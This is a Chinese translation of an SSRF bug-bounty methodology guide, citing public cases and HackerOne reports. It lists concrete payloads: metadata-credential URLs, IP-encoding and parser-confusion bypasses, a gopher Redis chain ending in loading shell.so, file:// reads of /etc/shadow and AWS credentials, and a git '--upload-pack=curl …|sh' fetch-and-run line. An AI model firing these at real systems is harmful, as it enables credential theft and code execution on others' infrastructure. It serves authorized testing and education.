> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-ssrf.md](../../disclosed-reports/hunt-ssrf.md)

# hunt-ssrf — 模式库

> `hunt-ssrf` 背后的模式与可验证的公开示例。面向操作者的参考，而非完整枚举。引用的示例是任何读者都可搜索并验证的广泛讨论公开案例；未引用的模式是来自公开赏金披露、云安全研究和会议演讲的通用操作者知识。

SSRF 在影响阶梯上占据顶端位置，因为每个现代应用都位于一个*内部*服务多于外部服务的网络中——云元数据服务、内部管理 API、消息队列、缓存、密钥管理器。单个“获取此 URL”的原语成为进入 WAF 后方信任区的支点。下面的模式涵盖 IP 绕过武器库、协议强制武器库、渲染流水线子类，以及区分真实 SSRF 与 URL 回显噪声的 OOB 纪律。

## 引用的公开示例

### Capital One SSRF → AWS IMDS → S3 外泄（2019 年）

- **来源：** 美国司法部对 Paige Thompson 的法院文件，2019 年。广泛报道于主流技术媒体、AWS 事后复盘和云安全培训材料。
- **模式形态：** 位于 Capital One AWS 工作负载前方的错误配置 Web 应用防火墙允许 SSRF。攻击者到达位于 `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` 的 EC2 实例元数据服务（IMDSv1），获取实例角色的临时 IAM 凭证，并使用这些凭证列出和下载包含约 1 亿条客户记录的 S3 桶。
- **关键技巧：** 无需特殊协议强制——SSRF 原语接受普通 HTTP，且 IMDSv1 不要求任何头来释放凭证。IMDSv2（通过 `X-aws-ec2-metadata-token` 要求令牌）正是为应对此类而设计。
- **为什么重要：** AWS 托管目标上的任何 SSRF 都必须针对 IMDSv1、IMDSv2 令牌获取、GCP 元数据端点和 Azure IMDS 变体进行测试。“在服务器上获取任意 URL”的爆炸半径是“危及云角色”。始终如此。

### PortSwigger SSRF 研究与 Burp Collaborator 工作流

- **来源：** PortSwigger Research，James Kettle 及其他人的系列工作。主题包括 SSRF cheat sheet、通过 OOB 技术的盲 SSRF，以及将 Collaborator 集成到 Burp Suite 扫描工作流。可在 portswigger.net/research 搜索；引用该研究体系，而非特定 URL。
- **模式形态：** 通用操作者方法论——每个接受 URL 的参数都必须用 Collaborator 子域测试，因为带内信号（错误、状态差异、响应时序）不足以声称 SSRF。OOB 回调（DNS + HTTP）是区分 SSRF 与 URL 回显的关键。
- **关键技巧：** 按 sink 为 Collaborator 子域添加子标签（`import.<collab>`、`webhook.<collab>`、`dlsrc.<collab>`），使单个监听器能揭示数十个探测参数中*哪一个*触发。
- **为什么重要：** OOB 纪律是可信 SSRF 报告与 N/A 提交之间的区别。这是漏洞挖掘者从扫描器驱动测试转向操作者级工作时最重要的单一方法论改变。

### Snyk SSRF → Git 配置注入 → RCE 利用链

- **来源：** Snyk Security Research 博客，2022-2024 年多篇帖子，涵盖从获取任意 URL 原语到通过克隆到攻击者控制的包含 `--upload-pack=` 或 `--config=` 标志注入 URL 的 git URL 实现远程代码执行结果的利用链。按主题搜索——该类在 Snyk 文章和对应 CVE 中公开记录。
- **模式形态：** CI/CD 或构建系统端点接受“仓库 URL”参数。后端调用 `git clone <url>`。精心构造的 URL（例如 `--upload-pack=curl example.com|sh https://attacker.com/repo.git`）导致 `git` 将前导短横线解释为命令行标志，以构建用户身份实现命令执行。
- **关键技巧：** 这是输入*形态*上的 SSRF——从 URL 获取——但协议是 `git`，不是 HTTP，危险原语是 git 自己的标志解析，而非网络获取。只测试 HTTP 形态 SSRF 的操作者会完全错过。
- **为什么重要：** “SSRF”是“服务器发起、受攻击者输入影响的请求”的简写。当请求工具是 `git`、`curl`、`wget`、`ffmpeg`、`convert` 或 `wkhtmltopdf` 时，影响常超过普通网络获取——它到达工具特定的代码执行。

### DNS 重绑定作为 TOCTOU SSRF（长期研究）

- **来源：** 通用类别，数十年前首次记录于学术安全文献；由 NCC Group、Project Insecurity 及其他机构更新。可按主题搜索。
- **模式形态：** 服务器验证 URL 的主机名解析为公共 IP，然后在实际获取时*重新解析*主机名。攻击者控制一个 DNS 服务器，在第一次查询时返回公共 IP（通过验证），在第二次查询（实际获取）时返回 `127.0.0.1` 或 `169.254.169.254`。
- **关键技巧：** 执行 DNS 解析的 URL 验证器中的检查时/使用时漏洞（Time-Of-Check / Time-Of-Use）。防御是解析一次、验证解析出的 IP，并*使用已验证的 IP 获取*（或通过 `Host:` 头固定到它）。
- **为什么重要：** 任何具有表面 IP 允许列表防御的 SSRF 目标都应使用受控 DNS 服务器（`rbndr.us` 或自定义）测试。通过允许列表检查后成功获取内部 IP，即验证 DNS 重绑定作为原语。

---

### URL 获取功能 → SSRF（导入 / 预览 / 附件）

- **来源：** 通过项目导入 `remote_attachment_url` 的 SSRF（<https://hackerone.com/reports/826361>，$10,000）；通过文档“import as docs”功能的完全读取 SSRF（<https://hackerone.com/reports/1409727>，$5,000）；通过聊天 `preview_url` 端点到达内部服务的部分盲 SSRF（<https://hackerone.com/reports/1960765>，$6,000）。
- **模式形态：** 在服务端获取用户提供 URL 的功能——从 URL 导入、链接预览/展开、远程附件、从 URL 设置头像、webhook 测试器——是 SSRF 的主力。服务器以自身网络位置发出请求，到达内部主机、云元数据或链路本地地址。
- **关键技巧：** 清点每个“给我们一个 URL，我们来获取”的功能。测试内部目标（`http://169.254.169.254/`、`http://localhost:<admin-port>`、内部主机名）和盲外泄（Collaborator/OOB）。用重定向、DNS 重绑定和替代 IP 编码绕过允许列表。
- **为什么重要：** 最高频的 SSRF 入口点；导入/预览类主导已披露 SSRF。

### SSRF → 云元数据 / 内部控制平面 → 基础设施妥协

- **来源：** 通过分析/报告功能的严重 SSRF（<https://hackerone.com/reports/2262382>，$25,000）；到达元数据服务并导致基础设施子集中跨容器 root 访问的 SSRF（<https://hackerone.com/reports/341876>）。
- **模式形态：** SSRF 到达云实例元数据端点（`169.254.169.254/latest/meta-data/iam/security-credentials/`）并提取 IAM 角色凭证，或到达内部编排/管理 API。凭证 → 横向移动 → root/基础设施妥协。
- **关键技巧：** 一旦确认任何 SSRF，报告前始终尝试元数据端点和内部服务端口——当它产出凭证时，严重性（和赏金）跃升一个数量级。在 IMDSv2 上，串联 `PUT` 令牌步骤。
- **为什么重要：** 将“服务器发出了请求”的发现转化为完整基础设施接管。

### 协议 / 代理 SSRF（TURN、gopher、非 HTTP）

- **来源：** TURN 服务器允许 TCP/UDP 代理到内部网络和 AWS 元数据（<https://hackerone.com/reports/333419>，$3,500）。
- **模式形态：** 非 HTTP 中继（用于 WebRTC 的 TURN/STUN、开放代理、支持 gopher/dict 的获取器）将攻击者流量转发到任意内部主机/端口——比仅 HTTP 更广泛的 SSRF，可通过原始 TCP/UDP 到达数据库和元数据。
- **关键技巧：** 对实时/媒体功能，测试 TURN/STUN 中继是否接受任意对等地址（内部 IP、元数据）。对 HTTP 获取器，探测 `gopher://`/`dict://` 以到达非 HTTP 内部服务。
- **为什么重要：** 跳出“仅 HTTP SSRF”心智模型；到达 HTTP 获取无法到达的服务。

### 更多已公开披露报告（本类）

更多体现上述模式的高信号公开披露；请阅读来源以了解完整技术。

- <https://hackerone.com/reports/746024> — $4500
- <https://hackerone.com/reports/2429894> — $4860
- <https://hackerone.com/reports/671935> — $4000
- <https://hackerone.com/reports/374737> — $3500
- <https://hackerone.com/reports/892049> — $3000
- <https://hackerone.com/reports/1062888> — $2727
- <https://hackerone.com/reports/530974> — $0
- <https://hackerone.com/reports/2301565> — $2500
- <https://hackerone.com/reports/632101> — $0
- <https://hackerone.com/reports/590020> — $0
- <https://hackerone.com/reports/3176157> — $2000
- <https://hackerone.com/reports/549882> — $0
- <https://hackerone.com/reports/1189367> — $0
- <https://hackerone.com/reports/826097> — $1000
- <https://hackerone.com/reports/265050> — $1500
- <https://hackerone.com/reports/347139> — $1500
- <https://hackerone.com/reports/878779> — $0
- <https://hackerone.com/reports/2035332> — $500
- <https://hackerone.com/reports/508459> — $0
- <https://hackerone.com/reports/811136> — $1000
- <https://hackerone.com/reports/707014> — $1350
- <https://hackerone.com/reports/429617> — $1000
- <https://hackerone.com/reports/1719719> — $1000
- <https://hackerone.com/reports/398641> — $0
- <https://hackerone.com/reports/644238> — $0
- <https://hackerone.com/reports/3024673> — $0
- <https://hackerone.com/reports/305974> — $1000
- <https://hackerone.com/reports/1624140> — $1000

## 模式库

### 直接内部 IP 获取（无验证）

- **何时怀疑：** 集成 / 预览 / webhook / 导入端点上的 URL 参数。没有可见 URL 过滤器。
- **测试：** 将 URL 设为 `http://<collab>/x`。确认 Collaborator 交互后，测试 `http://127.0.0.1/`、`http://169.254.169.254/latest/meta-data/`、`http://169.254.169.254/computeMetadata/v1/?recursive=true&alt=json`（GCP，如果 SSRF 原语支持则带头 `Metadata-Flavor: Google`）、`http://169.254.169.254/metadata/instance?api-version=2021-02-01`（Azure，带头 `Metadata: true`）。
- **验证：** Collaborator 交互确认出站获取；响应体中的元数据响应或通过 OOB 回调确认到达。
- **赏金级别理由：** 云元数据可到达时为严重；否则为高。

### IP 编码绕过武器库

- **何时怀疑：** 过滤器按字面拒绝 `127.0.0.1` 或 `169.254.169.254`。
- **测试：** 迭代替代编码：
  - 十进制：`2130706433`（= 127.0.0.1）、`2852039166`（= 169.254.169.254）。
  - 八进制：`0177.0.0.1`、`0251.0376.0251.0376`。
  - 十六进制：`0x7f000001`、`0xa9fea9fe`。
  - 短形式：`127.1`、`0.0.0.0`、`0`。
  - IPv6 映射：`[::ffff:127.0.0.1]`、`[::ffff:7f00:0001]`、`[0:0:0:0:0:ffff:127.0.0.1]`。
  - 混合编码：`0x7f.1`、`127.0x00.0.0x01`。
- **验证：** 尽管有过滤器，内部获取成功。
- **赏金级别理由：** 绕过之后元数据可到达时为严重。

### DNS 重绑定（验证上的 TOCTOU）

- **何时怀疑：** 过滤器解析主机名、验证 IP 为公共，然后按主机名（而非按 IP）获取。
- **测试：** 使用受控 DNS 服务返回 `1.2.3.4`（通过公共 IP 检查），然后在下次查询时返回 `169.254.169.254`。让验证器针对该主机名。
- **验证：** 验证器批准，获取到达元数据，响应体包含 IAM 凭证或实例元数据。
- **赏金级别理由：** 严重。

### 重定向链 SSRF

- **何时怀疑：** 过滤器只检查*初始* URL；HTTP 客户端跟随重定向而不重新验证。
- **测试：** 托管 `https://attacker.tld/redirect.php` 返回 `Location: http://169.254.169.254/latest/meta-data/`。将 SSRF 参数设为你攻击者的 URL。
- **验证：** 服务器获取你的 URL（Collaborator HTTP 交互），然后跟随重定向到元数据端点，在响应中或向 OOB 返回元数据内容。
- **赏金级别理由：** 串联到元数据时为严重；否则为高。

### Gopher 协议走私到内部 Redis / Memcached / SMTP

- **何时怀疑：** 后端使用类似 `curl` 的获取（libcurl 默认支持 gopher、file、dict）。内部 Redis 或 Memcached 位于已知端口。
- **测试：** `gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A` 作为探测刷新 Redis；升级为 `CONFIG SET dir /var/lib/redis-write`、`CONFIG SET dbfilename shell.so`、`MODULE LOAD /var/lib/redis-write/shell.so` 以在某些 Redis 配置中实现 RCE。SMTP：`gopher://127.0.0.1:25/_HELO%20a%0D%0AMAIL...`。
- **验证：** 服务端状态变化（Redis 键设置、SMTP 消息发送），或携带内部数据外泄 payload 的 OOB 回调。
- **赏金级别理由：** 严重。Redis 上的 Gopher SSRF 是教科书式 RCE 利用链。

### File 协议（通过 SSRF 本地文件读取）

- **何时怀疑：** 相同后端获取工具。允许 `file://` URI。
- **测试：** `file:///etc/passwd`、`file:///proc/self/environ`、`file:///proc/self/cmdline`、`file:///etc/shadow`（很少可读但值得探测）、`file:///root/.aws/credentials`。
- **验证：** 文件内容出现在响应体或 OOB 中。
- **赏金级别理由：** 敏感文件可到达时为高。

### 通过 webhook 的盲 SSRF

- **何时怀疑：** 应用接受用户可配置的 webhook URL（通知、集成事件、“将更新发送到此 URL”）。
- **测试：** 将 webhook 配置到 Collaborator 子域，触发事件，等待 OOB。
- **验证：** 来自目标源 IP 的 Collaborator 交互。
- **赏金级别理由：** 独立时为低（合法功能）；初始 OOB 确认后，串联到通过精心构造 webhook URL 的内部网络探测时为高。

### 通过 PDF / 截图渲染的 SSRF

- **何时怀疑：** 应用从 HTML 生成 PDF 或截图——发票生成、报告导出、社交卡片预览。后端是 wkhtmltopdf、无头 Chrome 或 weasyprint。
- **测试：** 向渲染器处理的 HTML 中注入 `<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/...">` 或 `<iframe src="file:///etc/passwd">`。某些渲染器历史上允许从渲染的 HTML 使用 `file://`。
- **验证：** 渲染输出包含获取的内容，或来自渲染服务器的 OOB 回调。
- **赏金级别理由：** 高到严重。

### 通过 XML / SVG 的 SSRF（与 XXE 相邻）

- **何时怀疑：** 端点接受 XML 或 SVG 并在服务端解析。
- **测试：** 文档中引用外部实体 `<!ENTITY xxe SYSTEM "http://<collab>/x">`。或服务端渲染的 SVG `<image href="http://169.254.169.254/...">`。
- **验证：** OOB 交互或响应中的实体内容。
- **赏金级别理由：** 高。与 `hunt-xxe` 交叉。

### URL 解析器混淆

- **何时怀疑：** 服务器使用一个 URL 解析器验证（例如 Python 的 `urllib.parse`），另一个获取（例如 `requests`）。两个解析器对畸形 URL 的处理不同。
- **测试：** 类似 `http://allowed.tld#@169.254.169.254/`、`http://allowed.tld\@169.254.169.254/`、`http://169.254.169.254/?@allowed.tld`、`http://allowed.tld:80@169.254.169.254/` 的 payload。每个利用 `userinfo` / `host` / `fragment` 解析方式上的差异。
- **验证：** 验证器在 `allowed.tld` 上批准，获取器请求 `169.254.169.254`。
- **赏金级别理由：** 严重。

### IPv6 / 双栈混淆

- **何时怀疑：** 验证器只检查 IPv4 范围；后端通过 IPv6 解析并连接。
- **测试：** `[::1]`、`[::ffff:127.0.0.1]`、`[fd00::1]`、链路本地 IPv6 `[fe80::1%eth0]`。
- **验证：** 到达内部 IPv6 服务。
- **赏金级别理由：** 高。

### `0.0.0.0` 与短形式怪癖

- **何时怀疑：** 过滤器阻止 `127.0.0.1` 但不阻止 `0.0.0.0`。
- **测试：** `http://0.0.0.0/`、`http://0/`、`http://127.1/`。在许多 Linux 服务器上，`0.0.0.0` 路由到 localhost。
- **验证：** 到达 localhost 服务。
- **赏金级别理由：** 存在 localhost 服务时为高。

### 通过二阶 URL 的 SSRF

- **何时怀疑：** 应用在资料 / 设置中存储 URL；稍后，不同代码路径获取该 URL（头像更新、链接预览 cron 作业）。
- **测试：** 在资料字段存储 Collaborator URL；触发或等待二阶获取。
- **验证：** 延迟 OOB 回调，发生在二阶作业运行后。
- **赏金级别理由：** 高。延迟击败大多数扫描器。

### 通过特定云头 / 路径的云元数据

- **何时怀疑：** SSRF 到达某个端点，但云元数据服务要求特定头。
- **测试：** GCP 要求 `Metadata-Flavor: Google`——如果 SSRF 原语让你设置任意头（罕见），或你通过包含该头的强制协议发送，则直接测试。Azure 要求 `Metadata: true`。AWS IMDSv2 要求 PUT 获取令牌，然后 GET 带 `X-aws-ec2-metadata-token: <token>`。如果 SSRF 原语只支持 GET，IMDSv1 在遗留主机上可能仍可到达。
- **验证：** 响应或 OOB 中的元数据。
- **赏金级别理由：** 严重。

### 内部管理 / 管理 API 发现

- **何时怀疑：** 已确认 SSRF；元数据不可到达；目标运行 Kubernetes / Docker / 编排。
- **测试：** 探测 `http://kubernetes.default.svc/api/v1/`、`http://localhost:10250/pods/`、`http://localhost:8001/api/`、内部管理端口（8500 Consul、8080 Spring Boot Actuator、9200 Elasticsearch、5984 CouchDB、27017 MongoDB）。
- **验证：** 服务 banner / 管理 API 响应。
- **赏金级别理由：** 到达具有特权操作的管理端点时为严重。

---

## 反模式（误报陷阱）

### 错误消息中的 URL 回显

- **看起来像：** 服务器返回 500，响应体为 `"Could not fetch http://attacker.tld/x"`。
- **实际上是：** 错误模板中的字符串格式化。服务器可能从未发出出站请求——URL 只是被打印回给你。
- **如何证伪：** 在 URL 中植入 Burp Collaborator 子域并等待 30–120 秒。零 DNS 或 HTTP 交互 = 未发生获取，即使有回显。这是 SSRF 挖掘中的经典误报陷阱。教训参考（授权 SharePoint 评估）：SharePoint `/_layouts/15/download.aspx?SourceUrl=` 将每个 URL 回显到错误标题中；跨 12+ 参数放入 38 个 Collaborator 标记的 payload 产生零交互。该“回显”是客户端格式化；服务器解析的是 SharePoint 内部 SPFile 路径，而非出站 URL。

### 提及 URL 的带堆栈跟踪 500

- **看起来像：** 响应中的堆栈跟踪显示 `java.net.MalformedURLException: http://attacker.tld/x at ...`。看起来服务器尝试获取并失败。
- **实际上是：** 异常由解析器抛出，而非网络库。跟踪显示 URL 被*解析*（并拒绝）——而非被*获取*。
- **如何证伪：** 没有 OOB 就当没发生。植入语法有效的 Collaborator URL。如果仍无回调，代码路径从未到达网络调用。

### 将客户端获取声称为 SSRF

- **看起来像：** 页面通过 JavaScript 获取 URL，你找到注入 URL 的方法，浏览器开发工具显示该获取。
- **实际上是：** 客户端获取发生在*受害者浏览器*中。它们不是服务端请求；受 CORS 和同源策略约束；无法到达服务器内部网络。
- **如何证伪：** 确认请求源 IP 是服务器，而非受害者浏览器。如果请求显示浏览器 User-Agent 且源自受害者 IP，那是 CSRF / XSS 利用链，而非 SSRF。

### 将响应时序差异声称为盲 SSRF

- **看起来像：** 发送外部 URL 在 200ms 内返回；发送 `127.0.0.1:22` 在 5 秒后返回。看起来服务器尝试连接 localhost 并超时。
- **实际上是：** 时序差异可能仅来自 DNS 解析、URL 解析器分支、验证器侧不实际获取的网络探测，或速率限制。
- **如何证伪：** 植入 Collaborator。如果无 DNS 交互，未发生获取——时序来自流水线中更早的某个环节。仅当串联到真实影响时才将时序预言机报告为侧信道。
